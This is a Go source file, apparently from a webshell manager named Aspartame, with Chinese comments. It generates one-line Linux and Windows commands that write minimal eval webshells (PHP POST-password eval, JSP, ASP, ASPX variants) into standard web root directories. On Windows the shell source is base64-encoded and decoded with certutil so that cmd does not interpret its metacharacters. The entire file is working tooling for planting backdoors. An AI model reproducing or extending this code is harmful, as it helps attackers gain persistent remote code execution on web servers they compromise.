package generator

import (
	"encoding/base64"
	"path"
	"strings"
)

// evalDeployCommands 生成 EVAL 的一行部署命令。
//
// 为什么只做 EVAL：加密壳的源码同样可以写入，但需求只要“最简 eval”这一种；
// 这样命令短、可读，也避免了不同加密方式的密钥/运行时依赖。
//
// 转义策略：
//   - Linux：代码放在 POSIX 单引号里，内部的 ' 转成 '\”；路径同样处理。
//   - Windows：cmd 对 < > | & ^ % 等字符很敏感，因此把源码转成 base64，
//     用 echo 写入临时 .b64，再用系统自带 certutil 解码。base64 只含
//     A-Z a-z 0-9 + / =，不会被 cmd 当成元字符。
func evalDeployCommands(lang Lang, filename, password string) (deployLinux, deployWindows, pathLinux, pathWindows string) {
	code := evalShellCode(lang, password)
	if strings.TrimSpace(code) == "" {
		return "", "", "", ""
	}

	linuxDir, windowsDir := deployDirs(lang)
	pathLinux = path.Join(linuxDir, filename)
	pathWindows = windowsDir + `\` + filename

	linux := "mkdir -p " + posixQuote(linuxDir) + " && echo " + posixQuote(code) + " > " + posixQuote(pathLinux)

	b64 := base64.StdEncoding.EncodeToString([]byte(code))
	tmpName := "asp_" + safeDeployName(filename) + ".b64"
	windows := `if not exist "` + windowsDir + `" mkdir "` + windowsDir + `" >nul 2>nul & ` +
		`echo ` + b64 + ` > "%TEMP%\` + tmpName + `" && ` +
		`certutil -f -decode "%TEMP%\` + tmpName + `" "` + pathWindows + `" >nul && ` +
		`del "%TEMP%\` + tmpName + `" >nul 2>nul`
	return linux, windows, pathLinux, pathWindows
}

// evalShellCode 返回该语言“最简 eval”源码（与生成器同模板，
// 保证用这条命令部署出来的 shell 能被 Aspartame 正常连接）。
// PHP 使用 $_POST 密码 eval（密码可自定义），其它语言仍是无传参最简壳。
func evalShellCode(lang Lang, password string) string {
	switch lang {
	case LangPHP:
		return phpEval(password)
	case LangJSP:
		return jspEvalShell()
	case LangJSPX:
		return jspxEvalShell()
	case LangASP:
		return aspNoneEval()
	case LangASPX, LangASHX, LangASMX:
		code, err := dotnetEvalShell(lang)
		if err != nil {
			return ""
		}
		return code
	default:
		return ""
	}
}

// deployDirs 是各语言常见的 Web 根目录；UI 会提示用户可以按实际环境改路径。
func deployDirs(lang Lang) (linux, windows string) {
	switch lang {
	case LangJSP, LangJSPX:
		return "/opt/tomcat/webapps/ROOT", `C:\tomcat\webapps\ROOT`
	case LangPHP:
		return "/var/www/html", `C:\inetpub\wwwroot`
	case LangASP, LangASPX, LangASHX, LangASMX:
		// ASP 家族主要跑 IIS；Linux 目录仅作占位，方便用户改。
		return "/var/www/html", `C:\inetpub\wwwroot`
	default:
		return "/var/www/html", `C:\inetpub\wwwroot`
	}
}

// posixQuote 用单引号包住任意字符串（内部 ' 变成 '\”）。
func posixQuote(s string) string {
	return "'" + strings.ReplaceAll(s, "'", `'\''`) + "'"
}

// safeDeployName 把文件名压成只含字母数字下划线横线的临时名。
func safeDeployName(name string) string {
	var b strings.Builder
	for _, r := range name {
		switch {
		case r >= 'a' && r <= 'z', r >= 'A' && r <= 'Z', r >= '0' && r <= '9', r == '.', r == '-', r == '_':
			b.WriteRune(r)
		default:
			b.WriteByte('_')
		}
	}
	out := b.String()
	if out == "" {
		return "shell"
	}
	if len(out) > 80 {
		out = out[len(out)-80:]
	}
	return out
}
